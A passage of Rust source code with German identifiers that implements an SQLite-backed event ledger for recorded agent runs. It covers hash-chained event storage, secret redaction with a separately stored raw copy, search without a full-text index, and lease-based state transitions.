            text_geaendert |= text_anhaengen(&mut doc.error_text, fehler, MAX_FEHLER_ZEICHEN);
        }
    }

    if text_geaendert {
        verbindung.execute(
            "UPDATE run_search_doc
             SET backend = ?1, cwd = ?2, model = ?3, started_ts = ?4, updated_ts = ?5,
                 task = ?6, assistant_text = ?7, tool_text = ?8, error_text = ?9
             WHERE run_id = ?10",
            params![
                doc.backend,
                doc.cwd,
                doc.model,
                doc.started_ts,
                doc.updated_ts,
                doc.task,
                doc.assistant_text,
                doc.tool_text,
                doc.error_text,
                doc.run_id,
            ],
        )?;
    } else if meta_geaendert {
        // Aktualisiert nur Metadaten; der FTS5-UPDATE-Trigger feuert dabei nicht.
        verbindung.execute(
            "UPDATE run_search_doc
             SET backend = ?1, cwd = ?2, model = ?3, started_ts = ?4, updated_ts = ?5
             WHERE run_id = ?6",
            params![
                doc.backend,
                doc.cwd,
                doc.model,
                doc.started_ts,
                doc.updated_ts,
                doc.run_id,
            ],
        )?;
    }
    Ok(())
}

/// Schreibfreier Fallback fuer nur-lesend geoeffnete v1-Datenbanken ohne `run_search_fts`.
fn suche_ohne_fts(
    verbindung: &Connection,
    query: &str,
    limit: usize,
    backend_filter: Option<&str>,
    projekt_filter: Option<&str>,
) -> Result<Vec<SuchTreffer>, EventStoreFehler> {
    let woerter: Vec<String> = such_woerter(query)
        .into_iter()
        .map(|w| w.to_lowercase())
        .collect();
    if woerter.is_empty() {
        return Ok(Vec::new());
    }
    let mut zustaende = std::collections::HashMap::new();
    {
        let mut stmt = verbindung.prepare("SELECT run_id, zustand FROM lauf")?;
        let zeilen =
            stmt.query_map([], |z| Ok((z.get::<_, String>(0)?, z.get::<_, String>(1)?)))?;
        for eintrag in zeilen {
            let (id, zustand) = eintrag?;
            zustaende.insert(id, zustand);
        }
    }

    let mut stmt =
        verbindung.prepare("SELECT run_id, kanonisch FROM ereignis ORDER BY run_id, seq")?;
    let mut zeilen = stmt.query([])?;
    let mut docs: Vec<SuchDokument> = Vec::new();
    let mut aktuell: Option<SuchDokument> = None;
    while let Some(zeile) = zeilen.next()? {
        let run_id: String = zeile.get(0)?;
        let kanonisch: String = zeile.get(1)?;
        let Some(ereignis) = ereignis_gefiltert_parsen(&kanonisch) else {
            continue;
        };
        let Some(aenderung) = aenderung_aus_ereignis(&ereignis) else {
            continue;
        };
        if aktuell.as_ref().is_some_and(|d| d.run_id != run_id)
            && let Some(fertig) = aktuell.take()
        {
            docs.push(fertig);
        }
        let doc = aktuell.get_or_insert_with(|| SuchDokument::neu(run_id));
        doc.uebernehme(&aenderung);
    }
    if let Some(fertig) = aktuell {
        docs.push(fertig);
    }

    let projekt_klein = projekt_filter.map(str::to_lowercase);
    let mut treffer = Vec::new();
    for doc in docs {
        if let Some(b) = backend_filter
            && !doc.backend.eq_ignore_ascii_case(b)
        {
            continue;
        }
        if let Some(p) = &projekt_klein
            && !doc.cwd.to_lowercase().contains(p.as_str())
        {
            continue;
        }
        let gesamt = format!(
            "{}\n{}\n{}\n{}\n{}",
            doc.run_id, doc.task, doc.assistant_text, doc.tool_text, doc.error_text
        )
        .to_lowercase();
        if !woerter.iter().all(|w| gesamt.contains(w.as_str())) {
            continue;
        }
        let (feld, quelle) = [
            ("task", doc.task.as_str()),
            ("assistant_text", doc.assistant_text.as_str()),
            ("tool_text", doc.tool_text.as_str()),
            ("error_text", doc.error_text.as_str()),
            ("run_id", doc.run_id.as_str()),
        ]
        .into_iter()
        .find(|(_, text)| {
            let klein = text.to_lowercase();
            woerter.iter().any(|w| klein.contains(w.as_str()))
        })
        .unwrap_or(("task", doc.task.as_str()));
        let snippet = kalnor_geheimnis::filtern(&auftrag_vorschau(quelle));
        let task_preview = kalnor_geheimnis::filtern(&auftrag_vorschau(&doc.task));
        let state = zustaende
            .get(&doc.run_id)
            .cloned()
            .unwrap_or_else(|| "unknown".to_owned());
        treffer.push(SuchTreffer {
            run_id: doc.run_id,
            backend: if doc.backend.is_empty() {
                "unknown".to_owned()
            } else {
                doc.backend
            },
            model: if doc.model.is_empty() {
                "unknown".to_owned()
            } else {
                doc.model
            },
            cwd: doc.cwd,
            state,
            started_ts: doc.started_ts,
            updated_ts: doc.updated_ts,
            task_preview,
            snippet,
            matched_field: feld.to_owned(),
            rank_score: 1000,
        });
    }
    treffer.sort_by(|a, b| {
        b.updated_ts
            .cmp(&a.updated_ts)
            .then_with(|| b.run_id.cmp(&a.run_id))
    });
    treffer.truncate(limit);
    Ok(treffer)
}

fn jetzt_ms() -> i64 {
    let seit = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or(Duration::ZERO);
    seit.as_millis().min(i64::MAX as u128) as i64
}

fn lease_bis(jetzt: i64, lease_ms: u64) -> i64 {
    jetzt.saturating_add(i64::try_from(lease_ms).unwrap_or(i64::MAX))
}

fn sperre_event(
    verbindung: &Mutex<Connection>,
) -> Result<MutexGuard<'_, Connection>, EventStoreFehler> {
    verbindung
        .lock()
        .map_err(|_| EventStoreFehler::Intern("Verbindungs-Mutex vergiftet".to_owned()))
}

fn sperre_zustand(
    verbindung: &Mutex<Connection>,
) -> Result<MutexGuard<'_, Connection>, ZustandsFehler> {
    verbindung
        .lock()
        .map_err(|_| ZustandsFehler::Intern("Verbindungs-Mutex vergiftet".to_owned()))
}

fn event_u64_zu_i64(wert: u64) -> Result<i64, EventStoreFehler> {
    i64::try_from(wert)
        .map_err(|_| EventStoreFehler::Intern(format!("Wert {wert} passt nicht in i64")))
}

fn event_i64_zu_u64(wert: i64) -> Result<u64, EventStoreFehler> {
    u64::try_from(wert).map_err(|_| EventStoreFehler::Intern(format!("negativer Wert {wert}")))
}

fn zustand_u64_zu_i64(wert: u64) -> Result<i64, ZustandsFehler> {
    i64::try_from(wert)
        .map_err(|_| ZustandsFehler::Intern(format!("Wert {wert} passt nicht in i64")))
}

fn zustand_i64_zu_u64(wert: i64) -> Result<u64, ZustandsFehler> {
    u64::try_from(wert).map_err(|_| ZustandsFehler::Intern(format!("negativer Wert {wert}")))
}

fn lese_kopf(
    verbindung: &Connection,
    run_id: &RunId,
) -> Result<Option<LaufKopf>, EventStoreFehler> {
    let mut anfrage =
        verbindung.prepare("SELECT last_seq, head_hash, anzahl FROM kopf WHERE run_id = ?1")?;
    let ergebnis = anfrage.query_row(params![run_id.as_str()], |zeile| {
        Ok((
            zeile.get::<_, i64>(0)?,
            zeile.get::<_, String>(1)?,
            zeile.get::<_, i64>(2)?,
        ))
    });
    let Some((letzte_seq, head_hash, anzahl)) = ergebnis.optional()? else {
        return Ok(None);
    };
    Ok(Some(LaufKopf {
        letzte_seq: event_i64_zu_u64(letzte_seq)?,
        head_hash,
        anzahl: event_i64_zu_u64(anzahl)?,
    }))
}

fn lese_rohe_ereignisse(
    verbindung: &Connection,
    run_id: &RunId,
) -> Result<Vec<String>, EventStoreFehler> {
    let mut anfrage =
        verbindung.prepare("SELECT kanonisch FROM ereignis WHERE run_id = ?1 ORDER BY seq")?;
    let zeilen = anfrage.query_map(params![run_id.as_str()], |zeile| zeile.get::<_, String>(0))?;
    zeilen.collect::<Result<Vec<_>, _>>().map_err(Into::into)
}

/// Marker der Schwaerzung.
const MARKER: &str = "[geschwärzt:";

fn enthaelt_marker(wert: &serde_json::Value) -> bool {
    match wert {
        serde_json::Value::String(t) => t.contains(MARKER),
        serde_json::Value::Array(l) => l.iter().any(enthaelt_marker),
        serde_json::Value::Object(m) => m
            .iter()
            .any(|(k, w)| k.contains(MARKER) || enthaelt_marker(w)),
        _ => false,
    }
}

/// Passt der geschwaerzte Text `db` zum Rohtext `roh`? Die Stuecke von `db`
/// ausserhalb der Marker `[geschwärzt:NAME]` muessen in derselben
/// Reihenfolge im Rohtext stehen (erstes am Anfang, letztes am Ende).
fn text_passt(db: &str, roh: &str) -> bool {
    if db == roh {
        return true;
    }
    let mut stuecke = Vec::new();
    let mut rest = db;
    while let Some(p) = rest.find(MARKER) {
        stuecke.push(&rest[..p]);
        let Some(q) = rest[p..].find(']') else {
            return false;
        };
        rest = &rest[p + q + 1..];
    }
    stuecke.push(rest);
    if stuecke.len() < 2 {
        return false;
    }
    let (erstes, letztes) = (stuecke[0], stuecke[stuecke.len() - 1]);
    if !roh.starts_with(erstes)
        || !roh.ends_with(letztes)
        || roh.len() < erstes.len() + letztes.len()
    {
        return false;
    }
    let mut pos = erstes.len();
    let ende = roh.len() - letztes.len();
    for stueck in &stuecke[1..stuecke.len() - 1] {
        match roh[pos..ende].find(stueck) {
            Some(p) => pos += p + stueck.len(),
            None => return false,
        }
    }
    true
}

/// Gleiche Struktur bis auf Strings mit Marker.
fn struktur_passt(db: &serde_json::Value, roh: &serde_json::Value) -> bool {
    use serde_json::Value;
    match (db, roh) {
        (Value::String(a), Value::String(b)) => text_passt(a, b),
        (Value::Array(a), Value::Array(b)) => {
            a.len() == b.len() && a.iter().zip(b).all(|(x, y)| struktur_passt(x, y))
        }
        (Value::Object(a), Value::Object(b)) => {
            a.len() == b.len()
                && a.iter()
                    .all(|(k, x)| b.get(k).is_some_and(|y| struktur_passt(x, y)))
        }
        (a, b) => a == b,
    }
}

/// Prueft eine Roh-Zeile gegen die Datenbankzeile: Hash des gespeicherten
/// Ereignisses, mindestens eine Schwaerzung in der Ablage und strukturelle
/// Gleichheit bis auf die geschwaerzten Stellen.
fn roh_passt(db: &serde_json::Value, hash: &str, roh_payload: &serde_json::Value) -> bool {
    let Some(db_payload) = db.get("payload") else {
        return false;
    };
    hash_wert(db).is_ok_and(|h| h == hash)
        && enthaelt_marker(db_payload)
        && struktur_passt(db_payload, roh_payload)
}

/// Haengt ein Ereignis auf einer bereits offenen Verbindung an und liefert
/// das gespeicherte Ereignis. Die Transaktion wird vom Aufrufer verwaltet.
fn haenge_an_auf_verbindung(
    verbindung: &Connection,
    run_id: &RunId,
    ereignis: &NeuesEreignis,
    roh_aus: &mut Option<(u64, serde_json::Value, String)>,
) -> Result<Ereignis, EventStoreFehler> {
    let kopf = lese_kopf(verbindung, run_id)?;
    let (naechste_seq, vor_hash, alte_anzahl) = match kopf {
        None => (0_u64, GENESIS_HASH.to_owned(), 0_u64),
        Some(kopf) => (
            kopf.letzte_seq
                .checked_add(1)
                .ok_or_else(|| EventStoreFehler::Intern("seq ueberlaeuft".to_owned()))?,
            kopf.head_hash,
            kopf.anzahl,
        ),
    };
    let mut wert = serde_json::to_value(ereignis)?;
    let mut roh_payload: Option<serde_json::Value> = None;
    // Geheimnisfilter vor jedem persistenten Schreiben (nur der Freitext der
    // Payload; Umschlag und Hashkette entstehen danach aus dem Gefilterten).
    if let Some(payload) = wert.get("payload") {
        let gefiltert = kalnor_geheimnis::filtern_wert(payload);
        if &gefiltert != payload {
            roh_payload = Some(payload.clone());
        }
        wert["payload"] = gefiltert;
    }
    wert["run_id"] = serde_json::Value::String(run_id.as_str().to_owned());
    wert["seq"] = serde_json::Value::from(naechste_seq);
    wert["prev_hash"] = serde_json::Value::String(vor_hash.clone());
    pruefe_vertrag("event", &wert)
        .map_err(|fehler| EventStoreFehler::UngueltigesEreignis(fehler.to_string()))?;
    let kanonischer_text =
        kanonisch(&wert).map_err(|fehler| EventStoreFehler::Serialisierung(fehler.to_string()))?;
    let head_hash =
        hash_wert(&wert).map_err(|fehler| EventStoreFehler::Serialisierung(fehler.to_string()))?;
    // Die Roh-Kopie wird an den Hash des gespeicherten Ereignisses gebunden.
    *roh_aus = roh_payload.map(|p| (naechste_seq, p, head_hash.clone()));
    let neue_anzahl = alte_anzahl
        .checked_add(1)
        .ok_or_else(|| EventStoreFehler::Intern("Anzahl ueberlaeuft".to_owned()))?;
    verbindung.execute(
        "INSERT INTO ereignis (run_id, seq, kanonisch) VALUES (?1, ?2, ?3)",
        params![
            run_id.as_str(),
            event_u64_zu_i64(naechste_seq)?,
            kanonischer_text
        ],
    )?;
    verbindung.execute(
        "INSERT INTO kopf (run_id, last_seq, head_hash, anzahl) VALUES (?1, ?2, ?3, ?4)
         ON CONFLICT(run_id) DO UPDATE SET last_seq = ?2, head_hash = ?3, anzahl = ?4",
        params![
            run_id.as_str(),
            event_u64_zu_i64(naechste_seq)?,
            head_hash,
            event_u64_zu_i64(neue_anzahl)?
        ],
    )?;
    let gespeichert = serde_json::from_value::<Ereignis>(wert).map_err(EventStoreFehler::from)?;
    indexiere_ereignis(verbindung, &gespeichert)?;
    Ok(gespeichert)
}

impl EventStore for SqliteLedger {
    fn anhaengen(
        &self,
        run_id: &RunId,
        ereignis: &NeuesEreignis,
    ) -> Result<Ereignis, EventStoreFehler> {
        let mut verbindung = sperre_event(&self.verbindung)?;
        let tx = verbindung.transaction_with_behavior(TransactionBehavior::Immediate)?;
        let mut roh = None;
        let gespeichert = haenge_an_auf_verbindung(&tx, run_id, ereignis, &mut roh)?;
        tx.commit()?;
        #[cfg(not(windows))]
        if let Some((seq, payload, hash)) = roh {
            self.roh_ablegen(run_id, seq, &hash, &payload);
        }
        Ok(gespeichert)
    }

    /// Ereignisse mit Rohtext: wo die Schwaerzung etwas geaendert hat, steht
    /// die Roh-Payload aus der 0600-Kopie. Das ist die Sicht fuer alle
    /// funktionalen Leser (Plan, Review, Befehle, Codebloecke, Freigaben).
    /// Fehlt die Kopie, bleibt der geschwaerzte Text.
    fn ereignisse(&self, run_id: &RunId) -> Result<Vec<Ereignis>, EventStoreFehler> {
        let rohe = {
            let verbindung = sperre_event(&self.verbindung)?;
            lese_rohe_ereignisse(&verbindung, run_id)?
        };
        let roh = self.roh_lesen(run_id);
        if roh.is_empty() {
            return rohe
                .iter()
                .map(|text| serde_json::from_str(text).map_err(EventStoreFehler::from))
                .collect();
        }
        rohe.iter()
            .map(|text| {
                let wert: serde_json::Value = serde_json::from_str(text)?;
                let Some(seq) = wert.get("seq").and_then(serde_json::Value::as_u64) else {
                    return serde_json::from_value(wert).map_err(EventStoreFehler::from);
                };
                if let Some(kandidaten) = roh.get(&seq) {
                    // Die erste Zeile, die zur Ablage passt, gilt; Rest wird verworfen.
                    for (hash, payload) in kandidaten {
                        if roh_passt(&wert, hash, payload) {
                            let mut mit_roh = wert.clone();
                            mit_roh["payload"] = payload.clone();
                            // Typfremde Roh-Payloads fuehren nie zu einem Lesefehler.
                            if let Ok(ereignis) = serde_json::from_value(mit_roh) {
                                return Ok(ereignis);
                            }
                        }
                    }
                    eprintln!(
                        "Warnung: Roh-Kopie {run_id} Ereignis {seq} passt nicht zur Ablage; verworfen",
                        run_id = run_id.as_str()
                    );
                }
                serde_json::from_value(wert).map_err(EventStoreFehler::from)
            })
            .collect()
    }

    fn kopf(&self, run_id: &RunId) -> Result<Option<LaufKopf>, EventStoreFehler> {
        let verbindung = sperre_event(&self.verbindung)?;
        lese_kopf(&verbindung, run_id)
    }

    fn lauf_ids(&self) -> Result<Vec<RunId>, EventStoreFehler> {
        let rohe = {
            let verbindung = sperre_event(&self.verbindung)?;
            let mut anfrage = verbindung.prepare(
                "SELECT run_id FROM kopf UNION SELECT run_id FROM ereignis ORDER BY run_id",
            )?;
            let zeilen = anfrage.query_map([], |zeile| zeile.get::<_, String>(0))?;
            zeilen.collect::<Result<Vec<_>, _>>()?
        };
        rohe.iter()
            .map(|text| {
                RunId::parse(text).map_err(|_| {
                    EventStoreFehler::Intern(format!("ungueltige Lauf-ID in der Datenbank: {text}"))
                })
            })
            .collect()
    }

    fn pruefe_lauf(&self, run_id: &RunId) -> Result<(), EventStoreFehler> {
        let (kopf, rohe) = {
            let mut verbindung = sperre_event(&self.verbindung)?;
            let tx = verbindung.transaction_with_behavior(TransactionBehavior::Deferred)?;
            (lese_kopf(&tx, run_id)?, lese_rohe_ereignisse(&tx, run_id)?)
        };
        let kopf = match kopf {
            Some(kopf) => kopf,
            None if rohe.is_empty() => {
                return Err(EventStoreFehler::LaufFehlt {
                    run_id: run_id.as_str().to_owned(),
                });
            }
            None => {
                return Err(EventStoreFehler::KopfFehlt {
                    run_id: run_id.as_str().to_owned(),
                });
            }
        };

        let mut werte = Vec::with_capacity(rohe.len());
        for (index, text) in rohe.iter().enumerate() {
            let wert: serde_json::Value = serde_json::from_str(text)?;
            let erwarteter_text = kanonisch(&wert)
                .map_err(|fehler| EventStoreFehler::Serialisierung(fehler.to_string()))?;
            if erwarteter_text != *text {
                let seq = wert
                    .get("seq")
                    .and_then(serde_json::Value::as_u64)
                    .unwrap_or(index as u64);
                return Err(EventStoreFehler::NichtKanonisch {
                    seq,
                    erwartet: erwarteter_text,
                    ist: text.clone(),
                });
            }
            let ist_run_id = wert
                .get("run_id")
                .and_then(serde_json::Value::as_str)
                .unwrap_or("");
            if ist_run_id != run_id.as_str() {
                return Err(EventStoreFehler::FremdeRunId {
                    erwartet: run_id.as_str().to_owned(),
                    ist: ist_run_id.to_owned(),
                });
            }
            werte.push(wert);
        }

        let ist = werte.len() as u64;
        if ist != kopf.anzahl {
            return Err(EventStoreFehler::Abschneiden {
                erwartet: kopf.anzahl,
                ist,
            });
        }
        let letztes = werte
            .last()
            .ok_or_else(|| EventStoreFehler::Intern("Kette leer".to_owned()))?;
        let letzte_seq = letztes
            .get("seq")
            .and_then(serde_json::Value::as_u64)
            .unwrap_or(u64::MAX);
        if letzte_seq != kopf.letzte_seq {
            return Err(EventStoreFehler::Abschneiden {
                erwartet: kopf.letzte_seq,
                ist: letzte_seq,
            });
        }
        pruefe_kette(&werte).map_err(EventStoreFehler::Kette)?;
        let letzter_hash = hash_wert(letztes)
            .map_err(|fehler| EventStoreFehler::Serialisierung(fehler.to_string()))?;
        if letzter_hash != kopf.head_hash {
            return Err(EventStoreFehler::KopfHashStimmtNicht {
                erwartet: kopf.head_hash,
                ist: letzter_hash,
            });
        }
        Ok(())
    }
}

fn lese_lauf(verbindung: &Connection, run_id: &RunId) -> Result<Option<LaufZeile>, ZustandsFehler> {
    let mut anfrage = verbindung.prepare(
        "SELECT zustand, revision, epoche, lease_owner, lease_bis_ms FROM lauf WHERE run_id = ?1",
    )?;
    let ergebnis = anfrage.query_row(params![run_id.as_str()], |zeile| {
        Ok((
            zeile.get::<_, String>(0)?,
            zeile.get::<_, i64>(1)?,
            zeile.get::<_, i64>(2)?,
            zeile.get::<_, Option<String>>(3)?,
            zeile.get::<_, i64>(4)?,
        ))
    });
    let Some((zustand, revision, epoche, lease_owner, lease_bis_ms)) = ergebnis.optional()? else {
        return Ok(None);
    };
    Ok(Some(LaufZeile {
        zustand,
        revision,
        epoche,
        lease_owner,
        lease_bis_ms,
    }))
}

fn ist_terminal(zustand: &str) -> Result<bool, ZustandsFehler> {
    let tabelle = Lebenszyklus::eingebettet()
        .map_err(|fehler| ZustandsFehler::Lebenszyklus(fehler.to_string()))?;
    Ok(tabelle.terminal.iter().any(|ziel| ziel.as_str() == zustand))
}

fn zeile_zu_laufzustand(run_id: &RunId, zeile: &LaufZeile) -> Result<LaufZustand, ZustandsFehler> {
    let epoche = zustand_i64_zu_u64(zeile.epoche)?;
    let revision = zustand_i64_zu_u64(zeile.revision)?;
    let lease = zeile
        .lease_owner
        .as_ref()
        .filter(|_| zeile.lease_bis_ms >= jetzt_ms())
        .map(|owner| Lease {
            owner: owner.clone(),
            epoche,
            bis_ms: zeile.lease_bis_ms,
        });
    Ok(LaufZustand {
        run_id: run_id.clone(),
        zustand: zeile.zustand.clone(),
        revision,
        epoche,
        lease,
    })
}

fn pruefe_cas(
    verbindung: &Connection,
    run_id: &RunId,
    owner: &str,
    erwartete_revision: u64,
    erwartete_epoche: u64,
    jetzt: i64,
) -> Result<LaufZeile, ZustandsFehler> {
    let zeile = lese_lauf(verbindung, run_id)?.ok_or_else(|| ZustandsFehler::LaufFehlt {
        run_id: run_id.as_str().to_owned(),
    })?;
    if ist_terminal(&zeile.zustand)? {
        return Err(ZustandsFehler::Beendet {
            run_id: run_id.as_str().to_owned(),
        });
    }
    let revision = zustand_i64_zu_u64(zeile.revision)?;
    if revision != erwartete_revision {
        return Err(ZustandsFehler::Revisionskonflikt {
            erwartet: erwartete_revision,
            ist: revision,
        });
    }
    let epoche = zustand_i64_zu_u64(zeile.epoche)?;
    if epoche != erwartete_epoche {
        return Err(ZustandsFehler::VeralteteEpoche {
            erwartet: erwartete_epoche,
            ist: epoche,
        });
    }
    if zeile.lease_owner.as_deref() != Some(owner) {
        return Err(ZustandsFehler::LeaseBelegt {
            run_id: run_id.as_str().to_owned(),
        });
    }
    if zeile.lease_bis_ms < jetzt {
        return Err(ZustandsFehler::LeaseBelegt {
            run_id: run_id.as_str().to_owned(),
        });
    }
    Ok(zeile)
}

impl StateStore for SqliteLedger {
    fn anlegen(&self, run_id: &RunId) -> Result<(), ZustandsFehler> {
        let mut verbindung = sperre_zustand(&self.verbindung)?;
        let tx = verbindung.transaction_with_behavior(TransactionBehavior::Immediate)?;
        if lese_lauf(&tx, run_id)?.is_some() {
            return Err(ZustandsFehler::Existiert {
                run_id: run_id.as_str().to_owned(),
            });
        }
        let initial = Lebenszyklus::eingebettet()
            .map_err(|fehler| ZustandsFehler::Lebenszyklus(fehler.to_string()))?
            .initial
            .clone();
        tx.execute(
            "INSERT INTO lauf (run_id, zustand, revision, epoche, lease_owner, lease_bis_ms)
             VALUES (?1, ?2, 0, 0, NULL, 0)",
            params![run_id.as_str(), initial],
        )?;
        tx.commit()?;
        Ok(())
    }

    fn zustand(&self, run_id: &RunId) -> Result<LaufZustand, ZustandsFehler> {
        let verbindung = sperre_zustand(&self.verbindung)?;
        let zeile = lese_lauf(&verbindung, run_id)?.ok_or_else(|| ZustandsFehler::LaufFehlt {
            run_id: run_id.as_str().to_owned(),
        })?;
        zeile_zu_laufzustand(run_id, &zeile)
    }

    fn lease_nehmen(
        &self,
        run_id: &RunId,
        owner: &str,
        lease_ms: u64,
    ) -> Result<Lease, ZustandsFehler> {
        let mut verbindung = sperre_zustand(&self.verbindung)?;
        let tx = verbindung.transaction_with_behavior(TransactionBehavior::Immediate)?;
        let zeile = lese_lauf(&tx, run_id)?.ok_or_else(|| ZustandsFehler::LaufFehlt {
            run_id: run_id.as_str().to_owned(),
        })?;
        if ist_terminal(&zeile.zustand)? {
            return Err(ZustandsFehler::Beendet {
                run_id: run_id.as_str().to_owned(),
            });
        }
        let jetzt = jetzt_ms();
        if zeile.lease_owner.is_some() && zeile.lease_bis_ms >= jetzt {
            return Err(ZustandsFehler::LeaseBelegt {
                run_id: run_id.as_str().to_owned(),
            });
        }
        let neue_epoche = zustand_i64_zu_u64(zeile.epoche)?
            .checked_add(1)
            .ok_or_else(|| ZustandsFehler::Intern("Epoche ueberlaeuft".to_owned()))?;
        let bis_ms = lease_bis(jetzt, lease_ms);
        tx.execute(
            "UPDATE lauf SET lease_owner = ?1, lease_bis_ms = ?2, epoche = ?3 WHERE run_id = ?4",
            params![
                owner,
                bis_ms,
                zustand_u64_zu_i64(neue_epoche)?,
                run_id.as_str()
            ],
        )?;
        tx.commit()?;
        Ok(Lease {
            owner: owner.to_owned(),
            epoche: neue_epoche,
            bis_ms,
        })
    }

    fn lease_erneuern(
        &self,
        run_id: &RunId,
        owner: &str,
        epoche: u64,
        lease_ms: u64,
    ) -> Result<Lease, ZustandsFehler> {
        let mut verbindung = sperre_zustand(&self.verbindung)?;
        let tx = verbindung.transaction_with_behavior(TransactionBehavior::Immediate)?;
        let zeile = lese_lauf(&tx, run_id)?.ok_or_else(|| ZustandsFehler::LaufFehlt {
            run_id: run_id.as_str().to_owned(),
        })?;
        if ist_terminal(&zeile.zustand)? {
            return Err(ZustandsFehler::Beendet {
                run_id: run_id.as_str().to_owned(),
            });
        }
        let aktuelle_epoche = zustand_i64_zu_u64(zeile.epoche)?;
        if aktuelle_epoche != epoche {
            return Err(ZustandsFehler::VeralteteEpoche {
                erwartet: epoche,
                ist: aktuelle_epoche,
            });
        }
        let jetzt = jetzt_ms();
        if zeile.lease_owner.as_deref() != Some(owner) || zeile.lease_bis_ms < jetzt {
            return Err(ZustandsFehler::LeaseBelegt {
                run_id: run_id.as_str().to_owned(),
            });
        }
        let bis_ms = lease_bis(jetzt, lease_ms);
        tx.execute(
            "UPDATE lauf SET lease_bis_ms = ?1 WHERE run_id = ?2",
            params![bis_ms, run_id.as_str()],
        )?;
        tx.commit()?;
        Ok(Lease {
            owner: owner.to_owned(),
            epoche,
            bis_ms,
        })
    }

    fn lease_abgeben(
        &self,
        run_id: &RunId,
        owner: &str,
        epoche: u64,
    ) -> Result<(), ZustandsFehler> {
        let mut verbindung = sperre_zustand(&self.verbindung)?;
        let tx = verbindung.transaction_with_behavior(TransactionBehavior::Immediate)?;
        let zeile = lese_lauf(&tx, run_id)?.ok_or_else(|| ZustandsFehler::LaufFehlt {
            run_id: run_id.as_str().to_owned(),
        })?;
        let aktuelle_epoche = zustand_i64_zu_u64(zeile.epoche)?;
        if aktuelle_epoche != epoche {
            return Err(ZustandsFehler::VeralteteEpoche {
                erwartet: epoche,
                ist: aktuelle_epoche,
            });
        }
        if zeile.lease_owner.as_deref() != Some(owner) {
            return Err(ZustandsFehler::LeaseBelegt {
                run_id: run_id.as_str().to_owned(),
            });
        }
        tx.execute(
            "UPDATE lauf SET lease_owner = NULL, lease_bis_ms = 0 WHERE run_id = ?1",
            params![run_id.as_str()],
        )?;
        tx.commit()?;
        Ok(())
    }

    fn lease_uebernehmen(
        &self,
        run_id: &RunId,
        owner: &str,
        lease_ms: u64,
    ) -> Result<Lease, ZustandsFehler> {
        let mut verbindung = sperre_zustand(&self.verbindung)?;
        let tx = verbindung.transaction_with_behavior(TransactionBehavior::Immediate)?;
        let zeile = lese_lauf(&tx, run_id)?.ok_or_else(|| ZustandsFehler::LaufFehlt {
            run_id: run_id.as_str().to_owned(),
        })?;
        if ist_terminal(&zeile.zustand)? {
            return Err(ZustandsFehler::Beendet {
                run_id: run_id.as_str().to_owned(),
            });
        }
        let jetzt = jetzt_ms();
        if zeile.lease_owner.is_some() && zeile.lease_bis_ms >= jetzt {
            return Err(ZustandsFehler::LeaseBelegt {
                run_id: run_id.as_str().to_owned(),
            });
        }
        let neue_epoche = zustand_i64_zu_u64(zeile.epoche)?
            .checked_add(1)
            .ok_or_else(|| ZustandsFehler::Intern("Epoche ueberlaeuft".to_owned()))?;
        let bis_ms = lease_bis(jetzt, lease_ms);
        tx.execute(
            "UPDATE lauf SET lease_owner = ?1, lease_bis_ms = ?2, epoche = ?3 WHERE run_id = ?4",
            params![
                owner,
                bis_ms,
                zustand_u64_zu_i64(neue_epoche)?,
                run_id.as_str()
            ],
        )?;
        tx.commit()?;
        Ok(Lease {
            owner: owner.to_owned(),
            epoche: neue_epoche,
            bis_ms,
        })
    }

    fn lease_brechen(
        &self,
        run_id: &RunId,
        alter_owner: &str,
        neuer_owner: &str,
        lease_ms: u64,
    ) -> Result<Lease, ZustandsFehler> {
        let mut verbindung = sperre_zustand(&self.verbindung)?;
        let tx = verbindung.transaction_with_behavior(TransactionBehavior::Immediate)?;
        let zeile = lese_lauf(&tx, run_id)?.ok_or_else(|| ZustandsFehler::LaufFehlt {
            run_id: run_id.as_str().to_owned(),
        })?;
        if ist_terminal(&zeile.zustand)? {
            return Err(ZustandsFehler::Beendet {
                run_id: run_id.as_str().to_owned(),
            });
        }
        if zeile.lease_owner.as_deref() != Some(alter_owner) {
            return Err(ZustandsFehler::LeaseBelegt {
                run_id: run_id.as_str().to_owned(),
            });
        }
        let neue_epoche = zustand_i64_zu_u64(zeile.epoche)?
            .checked_add(1)
            .ok_or_else(|| ZustandsFehler::Intern("Epoche ueberlaeuft".to_owned()))?;
        let bis_ms = lease_bis(jetzt_ms(), lease_ms);
        tx.execute(
            "UPDATE lauf SET lease_owner = ?1, lease_bis_ms = ?2, epoche = ?3 WHERE run_id = ?4",
            params![
                neuer_owner,
                bis_ms,
                zustand_u64_zu_i64(neue_epoche)?,
                run_id.as_str()
            ],
        )?;
        tx.commit()?;
        Ok(Lease {
            owner: neuer_owner.to_owned(),
            epoche: neue_epoche,
            bis_ms,
        })
    }

    fn uebergang(
        &self,
        run_id: &RunId,
        nach: &str,
        erwartete_revision: u64,
        erwartete_epoche: u64,
        owner: &str,
    ) -> Result<u64, ZustandsFehler> {
        let mut verbindung = sperre_zustand(&self.verbindung)?;
        let tx = verbindung.transaction_with_behavior(TransactionBehavior::Immediate)?;
        let zeile = pruefe_cas(
            &tx,
            run_id,
            owner,
            erwartete_revision,
            erwartete_epoche,
            jetzt_ms(),
        )?;
        if !uebergang_erlaubt(&zeile.zustand, nach)
            .map_err(|fehler| ZustandsFehler::Lebenszyklus(fehler.to_string()))?
        {
            return Err(ZustandsFehler::VerbotenerUebergang {
                von: zeile.zustand.clone(),
                nach: nach.to_owned(),
            });
        }
        let neue_revision = erwartete_revision
            .checked_add(1)
            .ok_or_else(|| ZustandsFehler::Intern("Revision ueberlaeuft".to_owned()))?;
        tx.execute(
            "UPDATE lauf SET zustand = ?1, revision = ?2 WHERE run_id = ?3",
            params![nach, zustand_u64_zu_i64(neue_revision)?, run_id.as_str()],
        )?;
        tx.execute(
            "INSERT INTO uebergang (run_id, revision, von, nach, epoche, owner, ts_ms)
             VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7)",
            params![
                run_id.as_str(),
                zustand_u64_zu_i64(neue_revision)?,
                zeile.zustand,
                nach,
                zustand_u64_zu_i64(erwartete_epoche)?,
                owner,
                jetzt_ms()
            ],
        )?;
        tx.commit()?;
        Ok(neue_revision)
    }

    fn uebergaenge(&self, run_id: &RunId) -> Result<Vec<Uebergang>, ZustandsFehler> {
        let verbindung = sperre_zustand(&self.verbindung)?;
        let mut anfrage = verbindung.prepare(
            "SELECT revision, von, nach, epoche, owner, ts_ms FROM uebergang
             WHERE run_id = ?1 ORDER BY revision",
        )?;
        let zeilen = anfrage.query_map(params![run_id.as_str()], |zeile| {
